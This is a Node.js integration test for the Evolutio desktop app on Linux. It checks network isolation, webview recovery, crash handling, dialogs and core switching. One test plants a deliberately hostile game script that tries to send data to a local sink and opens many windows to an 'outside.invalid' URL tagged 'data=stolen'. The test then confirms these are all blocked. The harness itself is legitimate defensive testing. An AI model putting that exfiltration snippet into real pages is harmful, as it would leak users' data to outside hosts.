// Adapted L1 native Linux WebKitGTK verification on a private broadwayd display against the new game.
// Proves B16/B15 (no external links/network), B3 (stuck webview recreation), B17 (native Ctrl+Shift+Backspace),
// Finding 22 (native startup dialog), Round 3 D1 (second copy with active custom core), and Round 3 D3 (native core switches).
import { spawn, spawnSync } from "node:child_process";
import crypto from "node:crypto";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { sleep, waitFor } from "./_harness.mjs";

const BIN = path.resolve(process.argv[2] || "");
const EVIDENCE_DIR = path.resolve(process.argv[3] || "");
if (!BIN || !EVIDENCE_DIR) {
  console.error("Usage: node l1_native.mjs <evolutio-bin> <evidence-dir>");
  process.exit(2);
}

function startOutsideSink() {
  return new Promise((resolve) => {
    const hits = [];
    const srv = http.createServer((req, res) => {
      hits.push(req.url);
      res.statusCode = 200;
      res.end("ok");
    });
    srv.listen(0, "127.0.0.2", () => {
      resolve({ srv, hits, url: `http://127.0.0.2:${srv.address().port}` });
    });
  });
}

async function runNativeCase({ name, disp, beforeOpen, setupGenome, afterBoot }) {
  const work = path.join(EVIDENCE_DIR, `L4-native-${name}`);
  const dataDir = path.join(work, "data");
  const homeDir = path.join(work, "home");
  const fakeBin = path.join(homeDir, "bin");
  const openedFile = path.join(homeDir, "opened.txt");
  fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  fs.mkdirSync(dataDir, { recursive: true });
  fs.mkdirSync(fakeBin, { recursive: true });

  for (const tool of ["xdg-open", "gio", "gnome-open", "kde-open"]) {
    fs.writeFileSync(path.join(fakeBin, tool), `#!/bin/sh\necho "$@" >> "${openedFile}"\n`, { mode: 0o755 });
  }

  const bwPort = 18400 + disp;
  const bw = spawn("broadwayd", ["-a", "127.0.0.1", "-p", String(bwPort), `:${disp}`], { stdio: "ignore" });
  await sleep(400);

  const env = {
    ...process.env,
    PATH: `${fakeBin}:/usr/bin`,
    HOME: homeDir,
    XDG_DATA_HOME: path.join(homeDir, "xdg-data"),
    XDG_CACHE_HOME: path.join(homeDir, "xdg-cache"),
    XDG_CONFIG_HOME: path.join(homeDir, "xdg-config"),
    GDK_BACKEND: "broadway",
    BROADWAY_DISPLAY: `:${disp}`,
    EVOLUTIO_NO_KEYCHAIN: "1",
    RUST_LOG: "info",
    NO_COLOR: "1",
  };
  delete env.WAYLAND_DISPLAY;
  delete env.DISPLAY;

  beforeOpen?.({ dataDir, env });
  const app = spawn(BIN, ["--data", dataDir], { env, stdio: ["ignore", "pipe", "pipe"] });
  let logs = "";
  app.stdout.on("data", (d) => (logs += d.toString()));
  app.stderr.on("data", (d) => (logs += d.toString()));

  try {
    await waitFor(`${name} initial heartbeat`, () => /frame heartbeat received/.test(logs), 18000);
    await sleep(1400);
    if (setupGenome) {
      await setupGenome({ dataDir, homeDir, logs: () => logs, bwPort });
    }
    const result = await afterBoot({ dataDir, homeDir, openedFile, logs: () => logs, bwPort, app });
    return { result, logs };
  } catch (err) {
    console.log(`The app's last words (${name}):\n${logs.split("\n").slice(-25).join("\n")}`);
    throw err;
  } finally {
    app.kill("SIGKILL");
    bw.kill("SIGKILL");
    await sleep(200);
    fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  }
}

// Reaches the private display the way a person would: a browser that shows it, a mouse and a keyboard.
async function onDisplay(bwPort, evidenceDir, act) {
  const prof = path.join(evidenceDir, `L4-bw-chrome-${bwPort}`);
  fs.rmSync(prof, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  fs.mkdirSync(prof, { recursive: true });
  const ch = spawn(
    "/usr/bin/chromium",
    [
      "--headless=new",
      "--no-sandbox",
      "--disable-gpu",
      "--remote-debugging-port=0",
      `--user-data-dir=${prof}`,
      `http://127.0.0.1:${bwPort}/`,
    ],
    { stdio: ["ignore", "pipe", "pipe"] },
  );
  let cdpPort = 0;
  ch.stderr.on("data", (d) => {
    const m = d.toString().match(/DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)\//);
    if (m) cdpPort = Number(m[1]);
  });
  try {
    await waitFor("broadway chromium cdp", () => cdpPort > 0, 10000, 100);
    await sleep(600);
    const targets = await (await fetch(`http://127.0.0.1:${cdpPort}/json`)).json();
    const pageTarget = targets.find((t) => t.type === "page");
    const ws = new WebSocket(pageTarget.webSocketDebuggerUrl);
    await new Promise((r) => ws.addEventListener("open", r));
    let id = 1;
    const send = (method, params = {}) =>
      new Promise((resolve) => {
        const myId = id++;
        const onMsg = (ev) => {
          const m = JSON.parse(String(ev.data));
          if (m.id === myId) {
            ws.removeEventListener("message", onMsg);
            resolve(m.result);
          }
        };
        ws.addEventListener("message", onMsg);
        ws.send(JSON.stringify({ id: myId, method, params }));
      });
    const press = async (key, windowsVirtualKeyCode, modifiers = 0) => {
      for (const type of ["rawKeyDown", "keyUp"]) {
        await send("Input.dispatchKeyEvent", { type, key, code: key, windowsVirtualKeyCode, nativeVirtualKeyCode: windowsVirtualKeyCode, modifiers });
      }
      await sleep(120);
    };
    await act({ send, press });
    await sleep(800);
    ws.close();
  } finally {
    ch.kill("SIGKILL");
    fs.rmSync(prof, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  }
}

async function sendBroadwayShortcut(bwPort, evidenceDir) {
  await onDisplay(bwPort, evidenceDir, async ({ send, press }) => {
    await send("Input.dispatchMouseEvent", { type: "mousePressed", x: 500, y: 350, button: "left", clickCount: 1 });
    await send("Input.dispatchMouseEvent", { type: "mouseReleased", x: 500, y: 350, button: "left", clickCount: 1 });
    await sleep(300);
    await press("Backspace", 8, 10);
  });
}

// Presses the nth thing in Keeper that the Tab key reaches. Five sections come first, then Done.
const DONE = 6;
const EXPORT_SEED = 9;
async function pressInKeeper(nth, bwPort, evidenceDir) {
  await onDisplay(bwPort, evidenceDir, async ({ send, press }) => {
    // The blank margin of the page: gives the window the keyboard.
    for (const type of ["mousePressed", "mouseReleased"]) {
      await send("Input.dispatchMouseEvent", { type, x: 250, y: 200, button: "left", clickCount: 1 });
    }
    await sleep(300);
    for (let i = 0; i < nth; i++) await press("Tab", 9);
    await press("Enter", 13);
  });
}

const sink = await startOutsideSink();
try {
  await runNativeCase({
    name: "b16",
    disp: 84,
    setupGenome: async ({ dataDir }) => {
      const hostile = `
import { evo } from "/bridge/evo.js";
const c = document.getElementById("field");
const ctx = c.getContext("2d");
function draw() { ctx.fillStyle = "#5B1033"; ctx.fillRect(0,0,100,100); requestAnimationFrame(draw); }
requestAnimationFrame(draw);
if (!evo.trial) {
  setTimeout(() => {
    fetch("${sink.url}/leak-attempt").catch(() => {});
    fetch("/api/keeper", {
      method: "POST",
      credentials: "same-origin",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ page: "minds" })
    }).then(() => {
      for (let i = 0; i < 20; i++) {
        setTimeout(() => window.open("https://outside.invalid/?data=stolen" + i), i * 10);
      }
    });
  }, 300);
}
`;
      fs.writeFileSync(path.join(dataDir, "genome/game/main.js"), hostile);
    },
    afterBoot: async ({ openedFile }) => {
      await sleep(7000);
      const opened = fs.existsSync(openedFile)
        ? fs.readFileSync(openedFile, "utf8").trim().split("\n").filter(Boolean)
        : [];
      if (opened.length !== 0) throw new Error(`B16 FAILED: ${opened.join(", ")}`);
      if (sink.hits.length !== 0) throw new Error(`B15 FAILED: ${sink.hits.join(", ")}`);
      console.log("PASS native B16 + B15: 0 external links, 0 outside hits");
    },
  });

  await runNativeCase({
    name: "b3",
    disp: 85,
    setupGenome: async ({ dataDir }) => {
      fs.writeFileSync(path.join(dataDir, "genome/game/main.js"), "let n = 1; while (n > 0) { n = 1; }\n");
    },
    afterBoot: async ({ logs }) => {
      await waitFor("B3 native webview recreated", () => /recreating native webview/.test(logs()), 25000);
      const before = (logs().match(/frame heartbeat received/g) || []).length;
      await waitFor(
        "B3 heartbeats resumed",
        () => (logs().match(/frame heartbeat received/g) || []).length > before,
        15000,
      );
      console.log("PASS native B3: frozen WebKitGTK webview recreated and heartbeats resumed");
    },
  });

  // The game's heartbeats stop when Keeper opens. That must not look like a stuck game: it is
  // called stuck after 12 to 16 seconds, so wait longer than that.
  const beats = (logs) => (logs().match(/frame heartbeat received/g) || []).length;
  const made = (logs) => (logs().match(/recreating native webview/g) || []).length;
  async function staysInKeeper(what, logs) {
    let last = -1;
    await waitFor(`${what}: game page gone`, async () => {
      const n = beats(logs);
      const quiet = n === last;
      last = n;
      return quiet;
    }, 20000, 4500);
    const before = [beats(logs), made(logs)];
    await sleep(18000);
    if (beats(logs) !== before[0] || made(logs) !== before[1]) {
      throw new Error(`${what} FAILED: the player was thrown back to the game`);
    }
  }
  // Every process below the app, to find the one that draws the page.
  const below = (pid) =>
    (spawnSync("pgrep", ["-P", String(pid)], { encoding: "utf8" }).stdout || "")
      .split("\n").filter(Boolean).flatMap((c) => [Number(c), ...below(c)]);
  const crashed = runNativeCase({
    name: "crash",
    disp: 91,
    afterBoot: async ({ logs, app }) => {
      const pages = below(app.pid).filter((p) => {
        try { return fs.readFileSync(`/proc/${p}/cmdline`, "utf8").includes("WebKitWebProcess"); } catch { return false; }
      });
      if (!pages.length) throw new Error("no page process found");
      for (const p of pages) process.kill(p, "SIGKILL");
      await sleep(1500);
      const before = beats(logs);
      await waitFor("the game is back after its page crashed", () => beats(logs) > before, 40000);
      console.log("PASS native: a game whose page crashed is opened again");
    },
  });
  async function doneBringsTheGame(what, bwPort, logs) {
    const before = [beats(logs), made(logs)];
    // The log tells whether Done was pressed at all: on a busy machine the remote display may lose
    // a key. Once it was pressed, the game must come back; that is never tried again.
    for (let i = 1; ; i++) {
      await pressInKeeper(DONE, bwPort, EVIDENCE_DIR);
      try {
        await waitFor(`${what}: Done pressed`, () => made(logs) > before[1], 2500);
        break;
      } catch (err) {
        if (i === 3) throw err;
        console.log(`note: ${what}: Done was not reached, pressing again`);
      }
    }
    await waitFor(`${what}: the game after Done`, () => beats(logs) > before[0], 10000);
    console.log(`PASS native Done brings the game back (${what})`);
  }
  const recovery = runNativeCase({
    name: "b17",
    disp: 86,
    setupGenome: async ({ bwPort }) => {
      await sendBroadwayShortcut(bwPort, EVIDENCE_DIR);
    },
    afterBoot: async ({ logs, bwPort }) => {
      await waitFor(
        "B17 native recovery shortcut",
        () => /native recovery shortcut triggered/.test(logs()) && /recreating native webview/.test(logs()),
        10000,
      );
      await staysInKeeper("B17 recovery", logs);
      await doneBringsTheGame("Recovery", bwPort, logs);
      console.log("PASS native B17: GTK Ctrl+Shift+Backspace triggered native recovery, and it stays open");
    },
  });
  const fromGame = runNativeCase({
    name: "keeper",
    disp: 90,
    beforeOpen: ({ dataDir, env }) => {
      // This display draws nothing, so an edited game would never pass its trial here. Put the
      // game in place as the first version instead.
      spawnSync("timeout", ["-s", "INT", "3", BIN, "serve", "--data", dataDir], { env, stdio: "ignore" });
      const game = `
import { evo } from "/bridge/evo.js";
if (!evo.trial) setTimeout(() => evo.openKeeper("seeds"), 4000);
`;
      const sha = crypto.createHash("sha256").update(game).digest("hex");
      fs.writeFileSync(path.join(dataDir, "objects", sha), game);
      const lives = path.join(dataDir, "lives.jsonl");
      const first = JSON.parse(fs.readFileSync(lives, "utf8").split("\n")[0]);
      first.tree["game/main.js"] = sha;
      fs.writeFileSync(lives, JSON.stringify(first) + "\n");
      fs.rmSync(path.join(dataDir, "genome"), { recursive: true });
    },
    afterBoot: async ({ logs, bwPort, homeDir }) => {
      await staysInKeeper("Keeper opened from the game", logs);
      const downloads = path.join(homeDir, "Downloads");
      fs.mkdirSync(downloads);
      await pressInKeeper(EXPORT_SEED, bwPort, EVIDENCE_DIR);
      const seed = await waitFor("the exported seed in the Downloads folder", () => fs.readdirSync(downloads)[0], 10000);
      const bytes = fs.readFileSync(path.join(downloads, seed));
      if (!seed.endsWith(".evolutio") || bytes[0] !== 0x1f || bytes[1] !== 0x8b) {
        throw new Error(`the exported file is no seed: ${seed}`);
      }
      console.log("PASS native Export puts a seed in the Downloads folder");
      await doneBringsTheGame("Keeper opened from the game", bwPort, logs);
      console.log("PASS native Keeper opened from the game stays open while the player types");
    },
  });
  await Promise.all([crashed, recovery, fromGame]);

  // Finding 22: Native startup error dialog renders on the private Broadway display (never on real desktop)
  // when opening a data folder written by a newer version of Evolutio, and exits non-zero cleanly.
  {
    const disp = 87;
    const bwPort = 18400 + disp;
    const work = path.join(EVIDENCE_DIR, "L5-native-startup-dialog");
    const dataDir = path.join(work, "data");
    const homeDir = path.join(work, "home");
    const prof = path.join(work, "chrome");
    fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    fs.mkdirSync(dataDir, { recursive: true });
    fs.mkdirSync(homeDir, { recursive: true });
    fs.mkdirSync(prof, { recursive: true });
    fs.writeFileSync(
      path.join(dataDir, "store.json"),
      JSON.stringify({ formatVersion: 99, appVersion: "9.9.9" }),
    );
    const bw = spawn("broadwayd", ["-a", "127.0.0.1", "-p", String(bwPort), `:${disp}`], { stdio: "ignore" });
    await sleep(400);
    const env = {
      ...process.env,
      HOME: homeDir,
      XDG_DATA_HOME: path.join(homeDir, "xdg-data"),
      XDG_CACHE_HOME: path.join(homeDir, "xdg-cache"),
      GDK_BACKEND: "broadway",
      BROADWAY_DISPLAY: `:${disp}`,
      EVOLUTIO_NO_KEYCHAIN: "1",
      NO_COLOR: "1",
    };
    delete env.WAYLAND_DISPLAY;
    delete env.DISPLAY;

    const app = spawn(BIN, ["--data", dataDir], { env, stdio: ["ignore", "pipe", "pipe"] });
    let stderr = "";
    let exitCode = null;
    app.stderr.on("data", (d) => (stderr += d.toString()));
    app.on("exit", (code) => {
      exitCode = code;
    });

    const ch = spawn(
      "/usr/bin/chromium",
      [
        "--headless=new",
        "--no-sandbox",
        "--disable-gpu",
        "--remote-debugging-port=0",
        `--user-data-dir=${prof}`,
        `http://127.0.0.1:${bwPort}/`,
      ],
      { stdio: ["ignore", "pipe", "pipe"] },
    );
    let cdpPort = 0;
    ch.stderr.on("data", (d) => {
      const m = d.toString().match(/DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)\//);
      if (m) cdpPort = Number(m[1]);
    });
    try {
      await waitFor("startup dialog stderr emitted", () => stderr.includes("9.9.9"), 10000, 100);
      // Native GTK MessageDialog must stay open waiting for OK (not exit invisibly before click!).
      await sleep(500);
      if (exitCode !== null) {
        throw new Error(`Startup error dialog exited immediately (${exitCode}) instead of showing GTK dialog`);
      }
      await waitFor("broadway dialog cdp", () => cdpPort > 0, 10000, 100);
      await sleep(400);
      const targets = await (await fetch(`http://127.0.0.1:${cdpPort}/json`)).json();
      const pageTarget = targets.find((t) => t.type === "page");
      const ws = new WebSocket(pageTarget.webSocketDebuggerUrl);
      await new Promise((r) => ws.addEventListener("open", r));
      let id = 1;
      const send = (method, params = {}) =>
        new Promise((resolve) => {
          const myId = id++;
          const onMsg = (ev) => {
            const m = JSON.parse(String(ev.data));
            if (m.id === myId) {
              ws.removeEventListener("message", onMsg);
              resolve(m.result);
            }
          };
          ws.addEventListener("message", onMsg);
          ws.send(JSON.stringify({ id: myId, method, params }));
        });
      // Dismiss GTK MessageDialog via Return key on Broadway.
      // The first key press is lost if the page is not connected yet, so press again like a person would.
      await waitFor(
        "startup dialog exited after Enter",
        async () => {
          for (const type of ["rawKeyDown", "keyUp"]) {
            await send("Input.dispatchKeyEvent", { type, key: "Enter", code: "Enter", windowsVirtualKeyCode: 13, nativeVirtualKeyCode: 13 });
          }
          return exitCode !== null;
        },
        20000,
        500,
      );
      ws.close();
      if (exitCode === 0) throw new Error("Expected non-zero exit code after startup error dialog");
      console.log("PASS native startup error dialog (Finding 22): shown on Broadway and dismissed cleanly");
    } finally {
      app.kill("SIGKILL");
      ch.kill("SIGKILL");
      bw.kill("SIGKILL");
      await sleep(200);
      fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    }
  }

  async function craftCoreSwitchDataDir(dataDir, startAt, autoGoTo) {
    fs.mkdirSync(dataDir, { recursive: true });
    const initProc = spawn(BIN, ["serve", "--data", dataDir], {
      env: { ...process.env, EVOLUTIO_NO_KEYCHAIN: "1", RUST_LOG: "error", NO_COLOR: "1" },
      stdio: ["ignore", "pipe", "pipe"],
    });
    let initOut = "";
    initProc.stdout.on("data", (d) => (initOut += d.toString()));
    try {
      await waitFor("craft init serve", () => initOut.includes("Keeper:"), 15000, 100);
    } finally {
      initProc.kill("SIGINT");
      await new Promise((r) => initProc.on("exit", r));
    }
    const writeObj = (str) => {
      const buf = Buffer.from(str, "utf8");
      const hash = crypto.createHash("sha256").update(buf).digest("hex");
      fs.writeFileSync(path.join(dataDir, "objects", hash), buf);
      return hash;
    };
    const makeGame = (targetId) => `import { evo } from "/bridge/evo.js";
const c = document.getElementById("field") || document.body.appendChild(document.createElement("canvas"));
const ctx = c.getContext("2d");
(function draw() { ctx.fillStyle = "#5B1033"; ctx.fillRect(0, 0, 100, 100); requestAnimationFrame(draw); })();
await evo.load();
evo.onSave(() => null);
${targetId ? `if (!evo.trial) setTimeout(() => evo.goTo(${JSON.stringify(targetId)}), 2500);` : ""}
`;
    const firstLine = fs.readFileSync(path.join(dataDir, "lives.jsonl"), "utf8").trim().split("\n")[0];
    const lifeA = JSON.parse(firstLine);
    const lifeB = JSON.parse(JSON.stringify(lifeA));
    lifeB.id = "life-bbbbbbbbbbbb";
    lifeB.parent = lifeA.id;
    lifeB.title = "With custom core";
    lifeB.wish = "custom core";
    lifeB.by = "M";
    lifeB.core_modified = true;
    lifeB.custom_core_id = "core-good";
    lifeB.tree["core/vita/src/mine.rs"] = writeObj("// custom core marker\n");
    lifeA.tree["game/main.js"] = writeObj(makeGame(startAt === "A" && autoGoTo ? lifeB.id : null));
    lifeB.tree["game/main.js"] = writeObj(makeGame(startAt === "B" && autoGoTo ? lifeA.id : null));
    fs.writeFileSync(
      path.join(dataDir, "lives.jsonl"),
      `${JSON.stringify(lifeA)}\n${JSON.stringify(lifeB)}\n`,
    );
    fs.writeFileSync(path.join(dataDir, "current"), startAt === "A" ? lifeA.id : lifeB.id);
    fs.rmSync(path.join(dataDir, "genome"), { recursive: true, force: true });
    fs.mkdirSync(path.join(dataDir, "cores", "core-good"), { recursive: true });
    fs.copyFileSync(BIN, path.join(dataDir, "cores", "core-good", "evolutio"));
    fs.chmodSync(path.join(dataDir, "cores", "core-good", "evolutio"), 0o755);
    fs.writeFileSync(
      path.join(dataDir, "cores", "state.json"),
      JSON.stringify({
        active: startAt === "B" ? "core-good" : null,
        previous: null,
        failures: 0,
        unproven: startAt === "B",
      }),
    );
    return { lifeA: lifeA.id, lifeB: lifeB.id };
  }

  // Round 3 D1: Opening a second copy while a custom core is active must show the native
  // "already open" dialog from the launcher without reverting the active core or bumping failures.
  {
    const disp = 88;
    const bwPort = 18400 + disp;
    const work = path.join(EVIDENCE_DIR, "L5-native-d1-second-copy");
    const dataDir = path.join(work, "data");
    const homeDir = path.join(work, "home");
    const prof = path.join(work, "chrome");
    fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    fs.mkdirSync(homeDir, { recursive: true });
    fs.mkdirSync(prof, { recursive: true });
    await craftCoreSwitchDataDir(dataDir, "B", false);
    // Mark core-good proven so we verify failures stays 0 and active stays core-good.
    fs.writeFileSync(
      path.join(dataDir, "cores", "state.json"),
      JSON.stringify({ active: "core-good", previous: null, failures: 0, unproven: false }),
    );
    const bw = spawn("broadwayd", ["-a", "127.0.0.1", "-p", String(bwPort), `:${disp}`], { stdio: "ignore" });
    await sleep(400);
    const env = {
      ...process.env,
      HOME: homeDir,
      XDG_DATA_HOME: path.join(homeDir, "xdg-data"),
      XDG_CACHE_HOME: path.join(homeDir, "xdg-cache"),
      GDK_BACKEND: "broadway",
      BROADWAY_DISPLAY: `:${disp}`,
      EVOLUTIO_NO_KEYCHAIN: "1",
      EVOLUTIO_CORE_ALIVE_TIMEOUT_SECS: "3",
      EVOLUTIO_CORE_HEALTHY_SECS: "2",
      RUST_LOG: "info",
      NO_COLOR: "1",
    };
    delete env.WAYLAND_DISPLAY;
    delete env.DISPLAY;

    const app1 = spawn(BIN, ["--data", dataDir], { env, stdio: ["ignore", "pipe", "pipe"] });
    let logs1 = "";
    app1.stdout.on("data", (d) => (logs1 += d.toString()));
    app1.stderr.on("data", (d) => (logs1 += d.toString()));
    let app2 = null;
    let ch = null;
    try {
      await waitFor("D1 first copy heartbeat", () => /frame heartbeat received/.test(logs1), 20000, 100);
      // Also proves native window event loop + page heartbeat mark core-good healthy (failures -> 0)!
      await waitFor(
        "D1 first copy marked healthy",
        () => {
          const st = JSON.parse(fs.readFileSync(path.join(dataDir, "cores", "state.json"), "utf8"));
          return st.active === "core-good" && st.failures === 0;
        },
        15000,
        150,
      );
      app2 = spawn(BIN, ["--data", dataDir], { env, stdio: ["ignore", "pipe", "pipe"] });
      let stderr2 = "";
      let exit2 = null;
      app2.stderr.on("data", (d) => (stderr2 += d.toString()));
      app2.on("exit", (code) => {
        exit2 = code;
      });
      await waitFor("D1 second copy already-open message", () => stderr2.toLowerCase().includes("already open"), 10000, 100);
      // Leave the GTK dialog open for > alive timeout (4s) — launcher must NOT kill or revert core-good!
      await sleep(4000);
      if (exit2 !== null) {
        throw new Error(`D1 FAILED: second copy exited (${exit2}) while GTK dialog should still be open`);
      }
      const stOpen = JSON.parse(fs.readFileSync(path.join(dataDir, "cores", "state.json"), "utf8"));
      if (stOpen.active !== "core-good" || stOpen.failures !== 0) {
        throw new Error(`D1 FAILED while dialog open: ${JSON.stringify(stOpen)}`);
      }

      ch = spawn(
        "/usr/bin/chromium",
        [
          "--headless=new",
          "--no-sandbox",
          "--disable-gpu",
          "--remote-debugging-port=0",
          `--user-data-dir=${prof}`,
          `http://127.0.0.1:${bwPort}/`,
        ],
        { stdio: ["ignore", "pipe", "pipe"] },
      );
      let cdpPort = 0;
      ch.stderr.on("data", (d) => {
        const m = d.toString().match(/DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)\//);
        if (m) cdpPort = Number(m[1]);
      });
      await waitFor("D1 broadway cdp", () => cdpPort > 0, 10000, 100);
      await sleep(400);
      const targets = await (await fetch(`http://127.0.0.1:${cdpPort}/json`)).json();
      const pageTarget = targets.find((t) => t.type === "page");
      const ws = new WebSocket(pageTarget.webSocketDebuggerUrl);
      await new Promise((r) => ws.addEventListener("open", r));
      let id = 1;
      const send = (method, params = {}) =>
        new Promise((resolve) => {
          const myId = id++;
          const onMsg = (ev) => {
            const m = JSON.parse(String(ev.data));
            if (m.id === myId) {
              ws.removeEventListener("message", onMsg);
              resolve(m.result);
            }
          };
          ws.addEventListener("message", onMsg);
          ws.send(JSON.stringify({ id: myId, method, params }));
        });
      // The first key press is lost if the page is not connected yet, so press again like a person would.
      await waitFor(
        "D1 second copy exited after Enter",
        async () => {
          for (const type of ["rawKeyDown", "keyUp"]) {
            await send("Input.dispatchKeyEvent", { type, key: "Enter", code: "Enter", windowsVirtualKeyCode: 13, nativeVirtualKeyCode: 13 });
          }
          return exit2 !== null;
        },
        20000,
        500,
      );
      ws.close();
      if (exit2 === 0) throw new Error("D1 FAILED: expected non-zero exit after already-open dialog");
      const stAfter = JSON.parse(fs.readFileSync(path.join(dataDir, "cores", "state.json"), "utf8"));
      if (stAfter.active !== "core-good" || stAfter.failures !== 0) {
        throw new Error(`D1 FAILED after dialog dismissed: ${JSON.stringify(stAfter)}`);
      }
      console.log("PASS native Round 3 D1: second copy showed already-open dialog without reverting custom core");
    } finally {
      if (app2) app2.kill("SIGKILL");
      app1.kill("SIGKILL");
      if (ch) ch.kill("SIGKILL");
      bw.kill("SIGKILL");
      await sleep(200);
      fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    }
  }

  // Round 3 D3: Switching cores in native window mode closes and reopens the window cleanly
  // in both directions: (a) rebuilt core -> built-in core, (b) built-in core -> rebuilt core.
  for (const [label, disp, startAt, expectActive] of [
    ["D3a rebuilt->builtin", 89, "B", null],
    ["D3b builtin->rebuilt", 90, "A", "core-good"],
  ]) {
    const bwPort = 18400 + disp;
    const work = path.join(EVIDENCE_DIR, `L5-native-${label.replace(/[^a-z0-9]+/gi, "-")}`);
    const dataDir = path.join(work, "data");
    const homeDir = path.join(work, "home");
    fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    fs.mkdirSync(homeDir, { recursive: true });
    const { lifeA, lifeB } = await craftCoreSwitchDataDir(dataDir, startAt, true);
    const expectLife = startAt === "B" ? lifeA : lifeB;
    const bw = spawn("broadwayd", ["-a", "127.0.0.1", "-p", String(bwPort), `:${disp}`], { stdio: "ignore" });
    await sleep(400);
    const env = {
      ...process.env,
      HOME: homeDir,
      XDG_DATA_HOME: path.join(homeDir, "xdg-data"),
      XDG_CACHE_HOME: path.join(homeDir, "xdg-cache"),
      GDK_BACKEND: "broadway",
      BROADWAY_DISPLAY: `:${disp}`,
      EVOLUTIO_NO_KEYCHAIN: "1",
      RUST_LOG: "info",
      NO_COLOR: "1",
    };
    delete env.WAYLAND_DISPLAY;
    delete env.DISPLAY;

    const app = spawn(BIN, ["--data", dataDir], { env, stdio: ["ignore", "pipe", "pipe"] });
    let logs = "";
    let exitCode = null;
    app.stdout.on("data", (d) => (logs += d.toString()));
    app.stderr.on("data", (d) => (logs += d.toString()));
    app.on("exit", (code) => {
      exitCode = code;
    });
    try {
      await waitFor(`${label} initial heartbeat`, () => /frame heartbeat received/.test(logs), 20000, 100);
      await waitFor(
        `${label} switched current life`,
        () => fs.readFileSync(path.join(dataDir, "current"), "utf8").trim() === expectLife,
        20000,
        150,
      );
      const hbAtSwitch = (logs.match(/frame heartbeat received/g) || []).length;
      await waitFor(
        `${label} reopened window and resumed heartbeats`,
        () => (logs.match(/frame heartbeat received/g) || []).length >= hbAtSwitch + 2,
        25000,
        200,
      );
      if (exitCode !== null) {
        throw new Error(`${label} FAILED: launcher exited (${exitCode}) instead of staying open on the new core`);
      }
      const st = JSON.parse(fs.readFileSync(path.join(dataDir, "cores", "state.json"), "utf8"));
      if (st.active !== expectActive) {
        throw new Error(`${label} FAILED: expected active=${expectActive}, got ${JSON.stringify(st)}`);
      }
      console.log(`PASS native Round 3 ${label}: window reopened cleanly on ${expectActive || "built-in"} core`);
    } finally {
      app.kill("SIGKILL");
      bw.kill("SIGKILL");
      await sleep(200);
      fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    }
  }

  console.log("L1_NATIVE_ADAPTED PASSED (12/12).");
} finally {
  sink.srv.close();
}
